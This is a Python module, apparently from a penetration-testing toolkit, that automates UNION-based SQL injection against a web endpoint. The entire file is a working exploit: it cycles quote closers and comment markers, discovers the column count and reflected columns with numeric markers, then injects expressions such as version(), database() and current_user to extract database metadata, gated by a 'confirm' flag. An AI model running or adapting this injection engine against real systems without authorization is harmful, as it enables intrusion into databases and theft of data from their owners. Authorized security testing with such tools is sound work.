#!/usr/bin/env python3
"""sqli_extract.py - prove SQLi by extracting DB metadata, not just errors.

Read-only extraction of version/user/database via UNION. No table dumps and no
user rows.

The engine does not assume a quote style or column count. It tries several
closers/comments, finds the column count with distinct numeric markers, checks
which columns are reflected in the response, and only then places metadata
expressions in those columns. A value must be absent from the baseline.

Config (--sqli sqli.json):

{
  "confirm": true,
  "endpoint": "/rest/products/search",
  "param": "q",
  "method": "GET",
  "transport": "query",
  "closers": ["'", "')", "'))"],
  "comments": ["--", "-- ", "#"],
  "union": "UNION",
  "max_columns": 12
}
"""
import json
import re
import secrets
from typing import List
from urllib.parse import quote as urlquote, urljoin

import requests

try:
    from modules.injection import SQLI_ERROR_PATTERNS
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from injection import SQLI_ERROR_PATTERNS
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()
VERSION_RE = re.compile(r"\b\d+\.\d+(?:\.\d+)?(?:[-+~][\w.]+)?\b")
FILLERS = {"", "0", "1", "null", "none", "true", "false"}


def finding(severity, title, url, detail="", evidence="", confidence="confirmed"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "sqli_extract", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:400],
         "confidence": confidence}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _send(session, endpoint, method, transport, param, value):
    if method == "GET":
        sep = "&" if "?" in endpoint else "?"
        return session.get(f"{endpoint}{sep}{param}={urlquote(value, safe='%')}",
                           timeout=15, verify=False)
    if transport == "json":
        return session.request(method, endpoint, json={param: value},
                               timeout=15, verify=False)
    return session.request(method, endpoint, data={param: value},
                           timeout=15, verify=False)


def _error(resp):
    if resp is None:
        return True
    if resp.status_code >= 500:
        return True
    return any(re.search(p, resp.text or "", re.I) for p in SQLI_ERROR_PATTERNS)


def _keys_for(obj, needle, path=""):
    """Return JSON paths whose scalar value contains needle."""
    found = []
    if isinstance(obj, dict):
        for key, value in obj.items():
            child = f"{path}.{key}" if path else str(key)
            found += _keys_for(value, needle, child)
    elif isinstance(obj, list):
        for index, value in enumerate(obj):
            found += _keys_for(value, needle, f"{path}[{index}]")
    elif needle in str(obj):
        found.append(path)
    return found


def _get_path(obj, path):
    cur = obj
    for part in re.findall(r"[^.\[\]]+", path):
        if isinstance(cur, list):
            cur = cur[int(part)]
        else:
            cur = cur.get(part)
        if cur is None:
            return None
    return cur


def _json(resp):
    try:
        return resp.json()
    except Exception:  # noqa: BLE001
        return None


def _detect_columns(session, endpoint, method, transport, param, cfg, base_text):
    max_columns = int(cfg.get("max_columns", 12))
    closers = cfg.get("closers") or ["'", "')", "'))", '"']
    comments = cfg.get("comments") or ["--", "-- ", "#"]
    union = str(cfg.get("union") or "UNION").upper()

    for closer in closers:
        for comment in comments:
            for n in range(1, max_columns + 1):
                # Distinct numeric markers avoid string typing issues and let
                # us learn which result columns are actually rendered.
                base = 7300000 + n * 100
                markers = [str(base + i) for i in range(n)]
                payload = (f"test{closer} {union} SELECT "
                           f"{','.join(markers)}{comment}")
                r = _send(session, endpoint, method, transport, param, payload)
                if _error(r):
                    continue
                text = r.text or ""
                if any(m in base_text for m in markers):
                    continue
                doc = _json(r)
                reflected = []
                for pos, marker in enumerate(markers):
                    keys = _keys_for(doc, marker) if doc is not None else []
                    if keys:
                        reflected.append((pos, keys[0]))
                    elif marker in text:
                        reflected.append((pos, None))
                if reflected:
                    print(f"[*] sqli_extract: columns={n} closer={closer!r} "
                          f"comment={comment!r} reflected={[p for p, _ in reflected]}",
                          flush=True)
                    return n, closer, comment, union, reflected
    return None, None, None, union, []


def _extract_value(resp, key, text):
    doc = _json(resp)
    if doc is not None and key:
        # The reflected column is known; do not fall back to unrelated numbers.
        return _get_path(doc, key)
    if doc is not None:
        for value in _walk_scalars(doc):
            if isinstance(value, str) and VERSION_RE.search(value):
                return value
    m = VERSION_RE.search(text) if key is None else None
    return m.group(0) if m else None


def _walk_scalars(obj):
    if isinstance(obj, dict):
        for value in obj.values():
            yield from _walk_scalars(value)
    elif isinstance(obj, list):
        for value in obj:
            yield from _walk_scalars(value)
    else:
        yield obj


def _extract(base, cfg, session):
    endpoint = cfg.get("endpoint") or "/"
    endpoint = (endpoint if str(endpoint).startswith(("http://", "https://"))
                else urljoin(base, endpoint))
    param = cfg.get("param") or "q"
    method = str(cfg.get("method") or "GET").upper()
    transport = str(cfg.get("transport") or "query").lower()

    baseline = _send(session, endpoint, method, transport, param, "test")
    if baseline is None or _error(baseline):
        print("[skip] sqli_extract: baseline is an error", flush=True)
        return
    base_text = baseline.text or ""

    columns, closer, comment, union, reflected = _detect_columns(
        session, endpoint, method, transport, param, cfg, base_text)
    if columns is None:
        print("[skip] sqli_extract: UNION column count not confirmed", flush=True)
        return
    comment = comment or ""

    expressions = cfg.get("expressions") or [
        "version()", "sqlite_version()", "@@version", "database()",
        "current_user", "user()", "banner",
    ]
    for expr in expressions:
        for pos, key in reflected:
            vals = ["1"] * columns
            vals[pos] = expr
            payload = (f"test{closer} {union} SELECT "
                       f"{','.join(vals)}{comment}")
            r = _send(session, endpoint, method, transport, param, payload)
            if _error(r):
                continue
            text = r.text or ""
            value = _extract_value(r, key, text)
            if value is None:
                continue
            rendered = str(value)
            if rendered.lower() in FILLERS or rendered in base_text:
                continue
            if re.fullmatch(r"\d{6,}", rendered):
                continue  # our own marker leaked back
            finding("CRITICAL", f"SQLi data extraction: {expr}", endpoint,
                    f"{expr} -> {rendered}",
                    f"payload={payload}\ncolumns={columns}\n{text[:250]}")
            return


def run(targets: List[str], sqli: str = None, auth_token: str = None):
    if not sqli:
        print("[SKIP] sqli_extract: no --sqli config", flush=True)
        return []
    try:
        cfg = json.load(open(sqli))
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] sqli_extract: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True:
        print("[REFUSE] sqli_extract: confirm is not true", flush=True)
        return []
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"
    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        _extract(base, cfg, session)
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
